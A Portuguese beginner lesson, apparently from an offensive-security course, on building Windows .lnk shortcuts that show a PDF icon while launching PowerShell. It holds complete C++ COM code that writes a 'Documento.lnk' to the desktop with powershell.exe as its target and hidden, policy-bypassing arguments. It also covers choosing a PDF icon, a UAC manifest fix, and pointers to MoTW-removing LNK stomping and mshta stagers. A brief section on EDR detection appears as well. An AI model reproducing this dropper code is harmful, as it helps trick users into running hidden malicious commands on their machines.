# 📘 3.10 — Falsificação de Ícones de PDF via Atalho LNK — Nível Iniciante

> **Objetivo:** Entender o que é um arquivo `.lnk` (atalho do Windows), como ele funciona por dentro (COM `IShellLink`), como falsificar o ícone para parecer um PDF, e como o malware usa isso para enganar o usuário. Escrito para quem nunca programou COM ou nunca ouviu falar de `IShellLink`.

---

## 🧩 1. O Conceito (com suas palavras)

Um arquivo **`.lnk`** (atalho do Windows) é um **ponteiro** para outro arquivo. Quando você dá dois cliques em um `.lnk`, o Windows **não executa o `.lnk`**; ele lê o **caminho de destino** armazenado dentro do `.lnk` e executa **esse destino**.

O `.lnk` armazena **duas informações independentes**:
1. **O caminho de destino** (o que é executado ao clicar).
2. **O ícone** (o que o usuário vê no Explorador de Arquivos).

**A técnica:** o malware cria um `.lnk` com **ícone de PDF** (para o usuário ver um PDF) e **destino = `powershell.exe`** (para executar código malicioso). O usuário vê "Documento.pdf", clica, e o PowerShell roda em background.

**Por que isso importa?**
Porque o Windows, por padrão, **não mostra extensões de arquivo**. O usuário vê o **ícone** e o **nome** (ex: `Project Documentation`), mas não vê o `.lnk` no final. Ele acha que é um PDF real.

**Analogia:** Imagine que você tem uma **capa de livro** com o título "Receitas". Dentro da capa, não há receitas; há um **bilhete** que diz "vá até a cozinha e acenda o fogo". A capa engana; o bilhete executa. O `.lnk` é a capa; o destino é o bilhete.

---

## 🧠 2. A Lógica: Como o `.lnk` Funciona por Dentro (Passo a Passo)

O `.lnk` é um arquivo binário com uma estrutura específica (o **Shell Link Format**). Para criá-lo, você usa a **COM API** do Windows:

### 2.1 `IShellLink` — A Interface COM

`IShellLink` é a interface COM que representa um atalho. Ela tem métodos para configurar o atalho:

| Método | O que faz |
| :--- | :--- |
| `SetPath(pszFile)` | Define o **caminho de destino** (o que é executado). |
| `SetIconLocation(pszIconPath, iIcon)` | Define o **ícone** exibido no Explorador. |
| `SetArguments(pszArgs)` | Define os **argumentos** passados ao destino. |
| `SetDescription(pszName)` | Define o **texto de dica** (tooltip). |
| `SetWorkingDirectory(pszDir)` | Define o **diretório de trabalho**. |

**A chave da técnica:** `SetPath` e `SetIconLocation` são **completamente independentes**. Você pode definir o destino como `powershell.exe` e o ícone como um PDF.

### 2.2 `IPersistFile` — Salvar o `.lnk` em Disco

`IShellLink` é um objeto COM em memória. Para salvá-lo como um arquivo `.lnk`, você usa a interface `IPersistFile`:

| Método | O que faz |
| :--- | :--- |
| `Save(pszFileName, fRemember)` | Salva o objeto COM como um arquivo `.lnk`. |

### 2.3 `CLSID_ShellLink` — O Identificador da Classe

Para criar o objeto COM, você usa `CoCreateInstance` com o **CLSID** `{00021401-0000-0000-C000-000000000046}`.

### 2.4 O Fluxo Completo

```
CoInitialize(NULL)                          // inicializa COM
CoCreateInstance(CLSID_ShellLink, ...)      // cria o objeto IShellLink
psl->SetPath("C:\\Windows\\System32\\powershell.exe")  // define o destino
psl->SetIconLocation("C:\\Windows\\System32\\shell32.dll", 222) // define o ícone de PDF
psl->SetArguments("-c ...")                 // define os argumentos
psl->QueryInterface(IID_IPersistFile, &ppf) // obtém a interface de salvar
ppf->Save("C:\\Users\\user\\Desktop\\Documento.lnk", TRUE) // salva o .lnk
ppf->Release()                              // libera
psl->Release()                              // libera
CoUninitialize()                            // finaliza COM
```

---

## 💻 3. O Código: Criando o `.lnk` Falsificado (Linha por Linha)

Aqui está o código do curso, explicado linha por linha.

```cpp
#include <windows.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <iostream>
#include <string>

// Linker: shlwapi.lib, ole32.lib, uuid.lib

int main() {
    // 1. Inicializa a biblioteca COM
    CoInitialize(NULL);

    // 2. Cria o objeto IShellLink
    IShellLink* psl = NULL;
    HRESULT hr = CoCreateInstance(
        CLSID_ShellLink,       // classe COM: ShellLink
        NULL,                  // sem agregação
        CLSCTX_INPROC_SERVER,  // carrega no mesmo processo
        IID_IShellLink,        // interface desejada
        (void**)&psl           // onde guardar o ponteiro
    );

    if (SUCCEEDED(hr)) {
        // 3. Define o caminho de destino (o que é executado)
        psl->SetPath(L"C:\\Windows\\System32\\powershell.exe");

        // 4. Define os argumentos (o código malicioso)
        psl->SetArguments(L"-w hidden -nop -ep bypass -c \"...\"");

        // 5. Define o ícone (PDF)
        // Opção A: ícone de um arquivo .ico externo
        // psl->SetIconLocation(L"C:\\caminho\\pdfIcon.ico", 0);

        // Opção B: ícone de uma DLL do sistema (recomendado)
        psl->SetIconLocation(L"C:\\Windows\\System32\\shell32.dll", 222);

        // 6. Obtém a interface IPersistFile para salvar
        IPersistFile* ppf = NULL;
        hr = psl->QueryInterface(IID_IPersistFile, (void**)&ppf);

        if (SUCCEEDED(hr)) {
            // 7. Salva o .lnk em disco
            ppf->Save(L"C:\\Users\\user\\Desktop\\Documento.lnk", TRUE);
            ppf->Release();
        }

        psl->Release();
    }

    // 8. Finaliza COM
    CoUninitialize();
    return 0;
}
```

**O que cada linha faz:**
- `CoInitialize(NULL)` → inicializa a biblioteca COM para a thread atual. **Obrigatório** antes de qualquer operação COM.
- `CoCreateInstance(CLSID_ShellLink, ...)` → cria o objeto COM `IShellLink`.
- `psl->SetPath(...)` → define o **destino** (o que é executado). Aqui, o `powershell.exe`.
- `psl->SetArguments(...)` → define os **argumentos** passados ao destino.
- `psl->SetIconLocation(L"C:\\Windows\\System32\\shell32.dll", 222)` → define o **ícone** (o índice 222 da `shell32.dll` é um ícone de PDF). **A chave da técnica:** o ícone é independente do destino.
- `psl->QueryInterface(IID_IPersistFile, &ppf)` → obtém a interface `IPersistFile` (necessária para salvar).
- `ppf->Save(L"...\\Documento.lnk", TRUE)` → salva o `.lnk` em disco.
- `ppf->Release()` / `psl->Release()` → libera os objetos COM.
- `CoUninitialize()` → finaliza COM.

**Atenção:** o código usa `L` (wide string) porque as APIs COM trabalham com `wchar_t` (UTF-16).

---

## 🔍 4. O Ícone: Como Escolher o Índice Correto

O código usa `shell32.dll` com o índice `222`. Como saber que o índice `222` é um PDF?

**Ferramentas:**
- **Resource Hacker** → abre a `shell32.dll` e mostra os ícones com seus índices.
- **BeCyIconGrabber** → idem.
- **Imageres.dll** → outra DLL do sistema com muitos ícones.

**Alternativa:** use um arquivo `.ico` externo. O código encontra o diretório do executável com `GetModuleFileNameA` e anexa o nome do `.ico`.

```cpp
char buffer[MAX_PATH];
GetModuleFileNameA(NULL, buffer, MAX_PATH);
std::string::size_type pos = std::string(buffer).find_last_of("\\/");
std::string path = std::string(buffer).substr(0, pos);
std::wstring iconPath = std::wstring(path.begin(), path.end()) + L"\\pdfIcon.ico";
psl->SetIconLocation(iconPath.c_str(), 0);
```

**O que cada linha faz:**
- `GetModuleFileNameA(NULL, buffer, MAX_PATH)` → retorna o caminho completo do executável atual.
- `find_last_of("\\/")` → encontra a última barra (diretório).
- `substr(0, pos)` → extrai o diretório.
- `iconPath = ... + L"\\pdfIcon.ico"` → anexa o nome do ícone.
- `SetIconLocation(iconPath.c_str(), 0)` → define o ícone.

**Por que isso importa:** o ícone `.ico` deve estar **no mesmo diretório** do executável. Se você usar um caminho fixo (ex: `C:\Users\user\Desktop\pdfIcon.ico`), o `.lnk` **quebra** em outra máquina.

---

## 🛠️ 5. O Problema do UAC (Por Que o Executável Pede Admin)

O código **não** requer privilégios de administrador. Ele grava na **Área de Trabalho do usuário atual** (um caminho onde qualquer usuário pode gravar). Se o executável solicitar privilégios elevados, a causa está na **configuração do projeto Visual Studio**, não no código.

**Causa:** os modelos de projeto ATL às vezes definem o nível de execução do UAC como `requireAdministrator` no manifesto do aplicativo.

**Correção:**
```
Project Properties
  -> Configuration Properties
    -> Linker
      -> Manifest File
        -> UAC Execution Level: asInvoker
```
Recompile. O executável será executado **sem** privilégios de administrador.

---

## 🔬 6. O Teste (O Que Fazer para Provar que Entendeu)

1. **Compile** o código (x64, Visual Studio, linkando `shlwapi.lib`, `ole32.lib`, `uuid.lib`).
2. **Rode** o programa. Ele vai criar `Documento.lnk` na Área de Trabalho.
3. **Olhe o ícone:** deve ser um ícone de PDF (o índice `222` da `shell32.dll`).
4. **Habilite "Mostrar extensões de arquivo"** no Explorador. O nome deve ser `Documento.lnk` (não `Documento.pdf`).
5. **Clique com o botão direito** → **Propriedades**. Veja o **Destino** (`powershell.exe`) e os **Argumentos**. O ícone é de PDF, mas o destino é o PowerShell.
6. **Conclusão:** Se o ícone é de PDF e o destino é o PowerShell, você **entendeu** a falsificação.

---

## ⚠️ 7. O Que Pode Dar Errado (e Como Corrigir)

- **O `.lnk` não abre:** verifique se o `SetPath` aponta para um executável **existente**.
- **O ícone não aparece:** verifique se o caminho do `.ico` (ou da DLL) está correto e se o índice existe.
- **O `.lnk` pede admin:** verifique o UAC Execution Level no manifesto do projeto (deve ser `asInvoker`).
- **O EDR vê:** a sequência `CoCreateInstance(CLSID_ShellLink)` + `SetPath` para um executável que **não é um documento** é um **padrão de comportamento detectável**. O Sysmon Event ID 11 (File Create) captura a criação do `.lnk`. O caminho de destino é legível no formato binário do `.lnk`. Um `.lnk` cujo alvo é `powershell.exe` e cujo nome implica um documento é um **IOC de alta confiança**.

---

## 📚 8. Para Ir Além (O Que Estudar Depois)

- **LNK Stomping:** estude a técnica de criar um `.lnk` que faz o `explorer.exe` reescrever o arquivo, removendo a **Mark-of-the-Web (MoTW)** antes do SmartScreen avaliar [citation:4].
- **Double Extension:** estude a técnica de usar **duas extensões** (ex: `Documento.pdf.lnk`) para enganar o usuário [citation:15].
- **Icon Smuggling:** estude como usar ícones de DLLs do sistema (`imageres.dll`, `shell32.dll`) para parecer um documento [citation:7].
- **LNK + PowerShell:** estude como combinar o `.lnk` com um **stager** em PowerShell (ex: `mshta.exe` + HTA remoto) para baixar o payload final [citation:2].

